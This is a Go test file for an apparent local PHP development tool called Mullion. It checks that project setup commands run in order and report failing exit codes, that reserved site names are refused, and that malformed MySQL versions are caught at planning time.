func TestUpEndToEndRunsRealSetupCommands(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the commands below are POSIX shell")
	}
	b := newUpBox(t)
	upRunCommand = func(ctx context.Context, a *App, site, command string, out io.Writer) (int, error) {
		b.log("run %s", command)
		return a.RunProjectCommand(ctx, site, command, func(p []byte) { out.Write(p) })
	}
	dir := freshClone(t)
	writeFiles(t, dir, map[string]string{"mullion.yml": strings.Replace(freshYML,
		"  - composer install\n  - npm ci\n",
		"  - mkdir -p vendor && printf '<?php' > vendor/autoload.php\n  - echo \"setup ran in $(basename \"$PWD\") with APP_URL=$(grep ^APP_URL .env)\"\n", 1)})
	p := b.plan(dir, UpOptions{})
	out, err := b.run(p)
	if err != nil {
		t.Fatalf("%v\n%s", err, out)
	}
	if !strings.Contains(out, "setup ran in shop with APP_URL=APP_URL=https://shop.test") {
		t.Errorf("output:\n%s", out)
	}
	if !fileExists(filepath.Join(dir, "vendor", "autoload.php")) {
		t.Error("the setup command did not run in the project")
	}
	got := strings.Join(b.events, "\n")
	if i, j := strings.Index(got, "run echo"), strings.Index(got, "server shop octane"); i < 0 || j < i {
		t.Errorf("order:\n%s", got)
	}
	if p := b.plan(dir, UpOptions{}); !p.Empty() {
		t.Errorf("second plan: %+v", p.Steps)
	}
	// A failing command stops the run with its exit code.
	writeFiles(t, dir, map[string]string{"mullion.yml": "version: 1\nname: shop\nsetup:\n  - exit 7\n"})
	if _, err := b.run(b.plan(dir, UpOptions{})); err == nil || !strings.Contains(err.Error(), "exit code 7") {
		t.Errorf("err = %v", err)
	}
}

// A file can't take the name of one of Mullion's own sites (mail.test is
// the Mail inbox, phpmyadmin.test the admin tool…).
func TestUpRefusesMullionsOwnSiteNames(t *testing.T) {
	b := newUpBox(t)
	for _, name := range []string{"mail", "redis", "phpmyadmin", "adminer", "pgadmin", "mongo"} {
		dir := filepath.Join(t.TempDir(), "app")
		writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\nname: " + name + "\n"})
		if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "Mullion's own") {
			t.Errorf("%s: %v", name, err)
		}
		if _, err := b.a.PlanUp(dir, UpOptions{Name: "mine"}); err != nil {
			t.Errorf("%s with --name: %v", name, err)
		}
	}
}

// A MySQL version the installer can't take ("8") is refused in the plan,
// not halfway through the run.
func TestUpChecksTheMySQLVersionShape(t *testing.T) {
	b := newUpBox(t)
	dir := filepath.Join(t.TempDir(), "app")
	writeFiles(t, dir, map[string]string{"index.php": "", "mullion.yml": "version: 1\ndatabase:\n  engine: mysql\n  version: \"8\"\n"})
	if _, err := b.a.PlanUp(dir, UpOptions{}); err == nil || !strings.Contains(err.Error(), "8.4") {
		t.Errorf("err = %v", err)
	}
	// Installed already: the version only makes a note.
	b.dbInstalled["mysql"], b.dbRunning["mysql"] = "8.4.3", true
	b.dbs["mysql"] = []string{"app"}
	if _, err := b.a.PlanUp(dir, UpOptions{}); err != nil {
		t.Errorf("installed: %v", err)
	}
}
